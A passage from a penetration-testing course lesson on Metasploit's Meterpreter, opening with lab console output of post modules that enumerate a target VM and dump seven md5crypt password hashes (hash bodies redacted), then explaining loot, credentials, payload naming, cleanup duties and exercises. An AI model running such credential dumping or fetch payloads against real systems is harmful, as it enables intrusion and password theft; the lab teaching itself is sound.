[*] Linux version stored in /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_102882.txt
[*] User accounts stored in /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_780683.txt
[*] Installed Packages stored in /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_113786.txt
[*] Running Services stored in /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_714260.txt
[*] Cron jobs stored in /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_337560.txt
[*] Disk info stored in /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_479658.txt
[*] Logfiles stored in /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_733527.txt
[*] Setuid/setgid files stored in /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_039004.txt
[*] CPU Vulnerabilities stored in /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_887850.txt
[*] Post module execution completed
resource (post.rc)> use post/linux/gather/hashdump
resource (post.rc)> set SESSION 1
SESSION => 1
resource (post.rc)> run
[+] root:$1$/avpfBJ1$<----hash removed---->:0:0:root:/root:/bin/bash
[+] sys:$1$fUX6BPOt$<----hash removed---->:3:3:sys:/dev:/bin/sh
[+] klog:$1$f2ZVMS4K$<----hash removed---->:103:104::/home/klog:/bin/false
[+] <hidden>:$1$XN10Zj2c$<----hash removed---->:1000:1000:<hidden>,,,:/home/<hidden>:/bin/bash
[+] postgres:$1$Rw35ik.x$<----hash removed---->:108:117:PostgreSQL administrator,,,:/var/lib/postgresql:/bin/bash
[+] user:$1$HESu9xrH$<----hash removed---->:1001:1001:just a user,111,,:/home/user:/bin/bash
[+] service:$1$kR3ue7JZ$<----hash removed---->:1002:1002:,,,:/home/service:/bin/bash
[+] Unshadowed Password File: /home/kali/.msf4/loot/20261205185225_nslab_10.66.6.100_linux.hashes_591465.txt
[*] Post module execution completed
resource (post.rc)> loot

Loot
====

host         service  type                  name                   content     info                            path
----         -------  ----                  ----                   -------     ----                            ----
10.66.6.100           linux.version         linux_info.txt         text/plain  Linux Version                   /home/kali/.msf4/loot/20261205185213_nslab_10.66.6.100_linux.version_339799.txt
10.66.6.100           linux.enum.system                            text/plain  Linux version                   /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_102882.txt
10.66.6.100           linux.enum.system                            text/plain  User accounts                   /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_780683.txt
10.66.6.100           linux.enum.system                            text/plain  Installed Packages              /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_113786.txt
10.66.6.100           linux.enum.system                            text/plain  Running Services                /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_714260.txt
10.66.6.100           linux.enum.system                            text/plain  Cron jobs                       /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_337560.txt
10.66.6.100           linux.enum.system                            text/plain  Disk info                       /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_479658.txt
10.66.6.100           linux.enum.system                            text/plain  Logfiles                        /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_733527.txt
10.66.6.100           linux.enum.system                            text/plain  Setuid/setgid files             /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_039004.txt
10.66.6.100           linux.enum.system                            text/plain  CPU Vulnerabilities             /home/kali/.msf4/loot/20261205185223_nslab_10.66.6.100_linux.enum.syste_887850.txt
10.66.6.100           linux.passwd          passwd.tx              text/plain  Linux Passwd File               /home/kali/.msf4/loot/20261205185224_nslab_10.66.6.100_linux.passwd_054711.txt
10.66.6.100           linux.shadow          shadow.tx              text/plain  Linux Password Shadow File      /home/kali/.msf4/loot/20261205185224_nslab_10.66.6.100_linux.shadow_004074.txt
10.66.6.100           linux.passwd.history  opasswd.tx             text/plain  Linux Passwd History File       /home/kali/.msf4/loot/20261205185225_nslab_10.66.6.100_linux.passwd.his_144230.txt
10.66.6.100           linux.hashes          unshadowed_passwd.pwd  text/plain  Linux Unshadowed Password File  /home/kali/.msf4/loot/20261205185225_nslab_10.66.6.100_linux.hashes_591465.txt

resource (post.rc)> creds
Credentials
===========

id  host  origin       service  public    private                             realm  private_type        JtR Format  cracked_password
--  ----  ------       -------  ------    -------                             -----  ------------        ----------  ----------------
1         10.66.6.100           root      $1$/avpfBJ1$<----hash removed---->         Nonreplayable hash  md5
2         10.66.6.100           sys       $1$fUX6BPOt$<----hash removed---->         Nonreplayable hash  md5
3         10.66.6.100           klog      $1$f2ZVMS4K$<----hash removed---->         Nonreplayable hash  md5
4         10.66.6.100           <hidden>  $1$XN10Zj2c$<----hash removed---->         Nonreplayable hash  md5
5         10.66.6.100           postgres  $1$Rw35ik.x$<----hash removed---->         Nonreplayable hash  md5
6         10.66.6.100           user      $1$HESu9xrH$<----hash removed---->         Nonreplayable hash  md5
7         10.66.6.100           service   $1$kR3ue7JZ$<----hash removed---->         Nonreplayable hash  md5

resource (post.rc)> sessions -K
[*] Killing all sessions...
[*] 10.66.6.100 - Meterpreter session 1 closed.
resource (post.rc)> sleep 2
resource (post.rc)> exit
total 112
-rw-rw---- 1 kali kali   674 Dec  5 18:52 20261205185213_nslab_10.66.6.100_linux.version_339799.txt
-rw-rw---- 1 kali kali   651 Dec  5 18:52 20261205185223_nslab_10.66.6.100_linux.enum.syste_039004.txt
-rw-rw---- 1 kali kali   702 Dec  5 18:52 20261205185223_nslab_10.66.6.100_linux.enum.syste_102882.txt
-rw-rw---- 1 kali kali 65536 Dec  5 18:52 20261205185223_nslab_10.66.6.100_linux.enum.syste_113786.txt
-rw-rw---- 1 kali kali   328 Dec  5 18:52 20261205185223_nslab_10.66.6.100_linux.enum.syste_337560.txt
-rw-rw---- 1 kali kali  1392 Dec  5 18:52 20261205185223_nslab_10.66.6.100_linux.enum.syste_479658.txt
-rw-rw---- 1 kali kali    53 Dec  5 18:52 20261205185223_nslab_10.66.6.100_linux.enum.syste_714260.txt
-rw-rw---- 1 kali kali   644 Dec  5 18:52 20261205185223_nslab_10.66.6.100_linux.enum.syste_733527.txt
-rw-rw---- 1 kali kali   219 Dec  5 18:52 20261205185223_nslab_10.66.6.100_linux.enum.syste_780683.txt
-rw-rw---- 1 kali kali    72 Dec  5 18:52 20261205185223_nslab_10.66.6.100_linux.enum.syste_887850.txt
-rw-rw---- 1 kali kali  1581 Dec  5 18:52 20261205185224_nslab_10.66.6.100_linux.passwd_054711.txt
-rw-rw---- 1 kali kali  1207 Dec  5 18:52 20261205185224_nslab_10.66.6.100_linux.shadow_004074.txt
-rw-rw---- 1 kali kali   567 Dec  5 18:52 20261205185225_nslab_10.66.6.100_linux.hashes_591465.txt
-rw-rw---- 1 kali kali     0 Dec  5 18:52 20261205185225_nslab_10.66.6.100_linux.passwd.his_144230.txt
root:0:/bin/bash
daemon:1:/bin/sh
bin:2:/bin/sh
sys:3:/bin/sh
sync:4:/bin/sync
```

- **`checkvm`** answered that the target appears to be a VirtualBox virtual machine. That is true, and it is a reminder that software on a machine can tell.
- **`enum_system`** printed three lines under `Info` and saved nine files. The first of the three on your run is the target's login banner; the course replaced it. The second is the kernel version, and the third says the module ran as root. Each `stored in` line names a file under `~/.msf4/loot`.
- **`hashdump`** printed seven accounts that have a password hash, each starting `$1$`, and saved a combined file it calls the unshadowed password file. It could read `/etc/shadow` only because the session is root's.
- **`loot`** lists fourteen records for the host: one of type `linux.version` saved as the first module started, nine from `enum_system` and four from `hashdump`, which saved its own copies of the two account files, an empty password-history file and the combined one.
- **`creds`** lists the seven hashes again, as credentials. The `private_type` column calls each a `Nonreplayable hash`: it can't be sent in place of the password, it has to be guessed. The `JtR Format` column says `md5`, the name the password-guessing tool John the Ripper uses for this format.
- The **`ls -l`** line shows who may read the saved files: the user `kali` and the group `kali`, and nobody else.
- The **`cut`** line reads one of the loot files like any other text file. It printed the name, user ID and shell of the first five accounts in the saved copy of `/etc/passwd`.

Stop and count what is now on Kali that wasn't there a few minutes ago: a copy of the target's account list, its package list, its cron jobs, and the password hashes of seven accounts including root. They are in two places, the files in `~/.msf4/loot` and the `nslab` workspace in the database. The scope's rule about them is one line: no use outside this lab. On a real engagement the rules of engagement say more, such as how collected credentials are stored, who may see them and when they are destroyed, and a tester reads that part before running a module with "dump" in its name. For this lab, delete the workspace when you finish, with `workspace -d nslab` as [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7) described; *Detecting and removing Meterpreter* shows that this removes the loot files as well. If you are going on to *Detecting and removing Meterpreter*, do it at the end of that lesson, because its script uses the `nslab` workspace.

Now end the sitting the way the scope says. Each session so far left a program file in `/` on the target: `find` showed two after the second session, and the session that ran the post modules left a third. The scope says to remove them. If you are going straight on to *Detecting and removing Meterpreter*, leave both VMs running exactly as they are. That lesson finds the files and removes them by hand, and its numbers assume this state. Otherwise shut Kali down normally, power the target off and restore its clean snapshot from PowerShell on your PC, as the setup page shows. The restore removes the files.

### Check your understanding

7. Where did you learn that `post/linux/gather/hashdump` can run through a plain shell session, and why did it succeed on this session when it would fail on [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7)'s distcc access?
8. After `post.rc` the hashes are in two places on Kali. Name both, and say what `scope.txt` allows you to do with them.
9. Every hash begins `$1$`. What does that prefix tell you, and why is it bad news for the machine's owner now that the hashes have been read?

## Common mistakes

**Running the default payload without reading it.** The default here starts a web server on the tester's machine, makes the target download a 1.2 MB program, and leaves that program on disk. Read the payload's name and options first, and make sure the scope covers what they describe.

**Mixing up `-c` and `-C`.** `sessions -i 1 -C` sends a Meterpreter command and `-c` sends a line to the target's shell, which starts new processes there. Know which one you mean, because they read differently in the target's process list.

**Treating loot as scratch files.** After one script, Kali held seven password hashes in a folder and in a database. Collected credentials are the most sensitive thing a test produces. Know before you collect them where they will be kept and when they will be destroyed.

**Assuming a closed session cleaned up after itself.** Every session in this lesson left its program file in `/`, and `sessions -K` removed none of them. The scope said to remove the payload files, and someone has to do it.

## Try it

This exercise takes about 25 minutes. Part 1 runs in WSL2 Ubuntu and needs only `openssl`, which the course's WSL2 Ubuntu already has. Parts 2 and 3 are written. Nothing here needs sudo, the network or the lab VMs.

**Part 1: Make the same kind of hash**

Purpose: see the format of the target's password hashes on your own machine, next to a current one.

Do: hash one made-up password two ways with a fixed salt, and count the characters at the end of each result.

**Linux**

```bash
# Make this lesson's folder in your lab guest and work in it
mkdir -p ~/m22lab/mtr && cd ~/m22lab/mtr
# Make an md5crypt hash (-1) of a made-up password with a fixed salt
openssl passwd -1 -salt NSLAB228 'correct-horse-battery'
# Make a SHA-512 crypt hash (-6) of the same password with the same salt
openssl passwd -6 -salt NSLAB228 'correct-horse-battery'
# Print how many characters follow the last dollar sign in the first hash
openssl passwd -1 -salt NSLAB228 'correct-horse-battery' | awk -F'$' '{print length($NF)}'
# Print the same count for the second hash
openssl passwd -6 -salt NSLAB228 'correct-horse-battery' | awk -F'$' '{print length($NF)}'
```

```text
$1$NSLAB228$tkDfVKMdX0oHMqjWOJ/G11
$6$NSLAB228$m1fj9rX3D5ZMkXKcAOjz8Lx17QU4xfgUotIBRDwfDpnP0LDW/fREj9mG8MfJVkZfmsDxC2NDqtmT1rwMKxGEz.
22
86
```

Expected: two hash lines and two numbers. The first line has the shape of every hash `hashdump` printed: `$1$`, the salt, then 22 characters, which is the part the course replaced in this lesson's output. The second begins `$6$`, the prefix `crypt(5)` gives for a method it names sha512crypt and calls acceptable for new hashes, and its last part is 86 characters long. The manual page of `openssl passwd` describes `-1` as the MD5 based BSD password algorithm and `-6` as a SHA512 based one. Which of your two lines could have come from this lesson's target, and what does the warning in `crypt(5)` about the first method mean for the seven accounts whose hashes were read?

**Part 2: Read three payload names**

Purpose: predict a payload's footprint from its name before anything runs.

Do: these three names are in the payload list of the course's Kali. For each one, write down whether it is Meterpreter, whether it arrives in one piece or in stages, and whether the target will download it with one of its own programs.

- `cmd/unix/reverse_netcat`
- `cmd/linux/http/x86/meterpreter/reverse_tcp`
- `cmd/linux/https/x86/meterpreter_reverse_tcp`

Expected: three short answers taken from the names alone, using the reading rule from the first section. Then say which of the three brings the least onto the target, and where in this course you have already seen it run.

**Part 3: Write the session record**

Purpose: turn the lesson's output into the record a tester owes the system's owner.

Do: make a table with one row for each of these questions and answer every one from `scope.txt` and the output in this lesson. What got onto the target, how, and under what names? Which account did it run as? What was read on the target? What was copied to the tester's machine, and where is it now? What was left on the target when the sessions were closed? What does the scope still require before the lab ends?

Expected: six rows with facts and no row that says "unknown". The row about what was copied must list the hashes, and the row about what was left must name the files you have seen.

## Summary

- Meterpreter is a payload that runs as its own program on the target, called the server, and takes structured requests from the console, called the client.
- A stageless payload is one complete program, named with an underscore; a staged one arrives in parts, named with a slash. A fetch payload makes the target download the program with a tool it already has.
- The payload's options predict its footprint: a command line, a web request, a file left on disk and a connection back.
- `sessions -C` sends a Meterpreter command and `-c` sends a shell command; extensions add commands, and several well-known ones exist only for Windows targets.
- Post modules gather facts through a session and save them as loot; hashes they find are also recorded as credentials, and both must be handled as the scope says.
- Every session left its program file on the target, and closing a session removed none of them; the scope's cleanup duty is still open when the last session closes.

### Key terms

- **Meterpreter:** A Metasploit payload that runs as its own program on the target and carries out structured requests from the tester's console.
- **Stageless payload:** A payload delivered as one complete program that includes everything it needs, in contrast to a staged payload that arrives in parts.
- **Fetch payload:** A command-line payload that makes the target download a program with a tool it already has, such as curl or wget, and then run it.
- **Extension:** A part that adds a group of commands to a running Meterpreter session, such as `stdapi`.
- **Post module:** A Metasploit module that works through a session that already exists, for example to gather system facts.
- **Loot:** What post modules bring back from a target, saved as files on the tester's machine and recorded in the workspace.

## Check your answers

1. **The underscore in `meterpreter_reverse_tcp`; `http` is how the program reaches the target.** A staged Meterpreter would be written with a slash. `http` means the target downloads it from a web server the console starts.
2. **The target is the server, and it is root because the FTP service was.** Metasploit's documentation calls the end on the target the server whichever side opened the connection. A payload runs as the account of the service it came through.
3. **From the download.** The target fetched the Meterpreter program from Kali's port 8080, and that one download makes up most of the capture. (In the course's run, the response's own header gave its size as 1,188,612 bytes.)
4. **Meterpreter itself made the first list and the target's `ps` made the second.** The first is a table with architecture and path columns that Meterpreter built. The second shows `/bin/sh -c` and `ps` as new processes under the payload's process.
5. **That the copy on Kali is identical to the file on the target.** A recorded pair of matching hashes lets anyone confirm later that the evidence wasn't altered in transit or afterward.
6. **That the extension is supported only by `windows/meterpreter*` payloads.** The techniques it carries are Windows techniques. A Linux defender should expect the account files to be read instead, and a Windows defender should expect the token and Mimikatz techniques the table lists.
7. **From `Compatible session types` on its `info` page; it succeeded because the session was root's.** `/etc/shadow` is readable only by root, and the distcc access ran as `daemon`.
8. **The files in `~/.msf4/loot` and the `creds` table of the `nslab` workspace.** The scope allows no use of the hashes outside this lab, and both copies are deleted when the lab ends.
9. **That the method is md5crypt, a salted but fast hash.** The manual page says it should not be used for new hashes. Whoever holds the hashes can try guesses offline very quickly, so every one of those passwords must be treated as known.

**Try it answers.**

1. The real run printed `$1$NSLAB228$` followed by 22 characters, a line beginning `$6$NSLAB228$`, and the numbers 22 and 86. **The first line has the target's format. The warning means that whoever holds those seven hashes can try guesses offline very quickly, so each of those passwords must be treated as known and changed.**
2. **`cmd/unix/reverse_netcat` is not Meterpreter and downloads nothing: it is the plain reverse shell [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7) ran. `cmd/linux/http/x86/meterpreter/reverse_tcp` is a fetch payload over HTTP whose Meterpreter part is staged, because of the slash. `cmd/linux/https/x86/meterpreter_reverse_tcp` is a fetch payload over HTTPS whose Meterpreter part is stageless, because of the underscore. The first brings the least: it is one command line and no program comes with it.**
3. **For example: the Meterpreter program, fetched by the target's `curl` from Kali's port 8080 after the exploit delivered one command line, stored in `/` under a random name each time; it ran as root; the hostname file, the process list, the account files and the system facts `enum_system` lists were read; one file and fourteen loot records were copied to Kali, including seven password hashes, now in `~/.msf4/loot` and the `nslab` workspace until deleted; `/avFETUQPyd` and `/hSVdMDOdVFSS` were seen in `/` after two sessions, and the third session left one more; still required: remove those files (by hand in *Detecting and removing Meterpreter*, or by the snapshot restore), power the target off and restore its clean snapshot, and delete the loot and the workspace.**

## Sources and further reading

Sources and facts checked as of December 5, 2026. The web pages below were read again on December 21, 2026, and every tool fact was read from the tool on the course's machines.

- Metasploit documentation, [Meterpreter overview](https://docs.metasploit.com/docs/using-metasploit/advanced/meterpreter/meterpreter.html): part of Metasploit since 2004, the original author and language, the other implementations, the server and client naming, the core and the `stdapi` extension.
- Metasploit documentation, [Meterpreter stageless mode](https://docs.metasploit.com/docs/using-metasploit/advanced/meterpreter/meterpreter-stageless-mode.html): staged and stageless payloads, and the slash and underscore naming.
- Metasploit documentation, [How to use fetch payloads](https://docs.metasploit.com/docs/development/developing-modules/guides/how-to-use-fetch-payloads.html), and Rapid7, [Fetch Payloads: A Shorter Path from Command Injection to Metasploit Session](https://www.rapid7.com/blog/post/2023/05/25/fetch-payloads-a-shorter-path-from-command-injection-to-metasploit-session/) (May 25, 2023): what a fetch payload is and the download programs it can use.
- Metasploit Framework 6.4.135 on Kali 2026.1, read on December 5, 2026: the payload's options, the session's `help` and `load -l`, `help sessions`, `search post/linux/gather`, and the payload list, and `info` for the three post modules and for `post/multi/manage/shell_to_meterpreter`.
- SentinelOne, [Metasploit Meterpreter: The Advanced and Powerful Payload](https://www.sentinelone.com/blog/meterpreter-advanced-powerful-metasploit-payload/): the three campaigns named as having used Meterpreter.
- OffSec, Metasploit Unleashed, [Fun with Incognito](https://www.offsec.com/metasploit-unleashed/fun-incognito/) and [Mimikatz](https://www.offsec.com/metasploit-unleashed/Mimikatz/): what the incognito and Mimikatz extensions do on Windows targets. Metasploit API documentation, [Kiwi](https://docs.metasploit.com/api/Rex/Post/Meterpreter/Extensions/Kiwi/Kiwi.html): the extension that takes credentials from Windows memory, credited to Mimikatz's author.
- MITRE ATT&CK: [T1003.008 /etc/passwd and /etc/shadow](https://attack.mitre.org/techniques/T1003/008/), [T1113 Screen Capture](https://attack.mitre.org/techniques/T1113/), [T1056.001 Keylogging](https://attack.mitre.org/techniques/T1056/001/), [T1134.001 Token Impersonation/Theft](https://attack.mitre.org/techniques/T1134/001/) and [S0002 Mimikatz](https://attack.mitre.org/software/S0002/).
- Manual pages `crypt(5)`, `shadow(5)`, `passwd(5)` and `openssl-passwd(1)` in WSL2 Ubuntu 24.04, read on December 5, 2026: the md5crypt and sha512crypt formats, the md5crypt warning, the `-1` and `-6` options, and the fields of the two account files.

---

Previous: [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7)

[Module 22 overview](00_Module_overview.md)

Next: [Detecting and removing Meterpreter](22-09_detecting-and-removing-meterpreter.md) (Lesson 22.9)
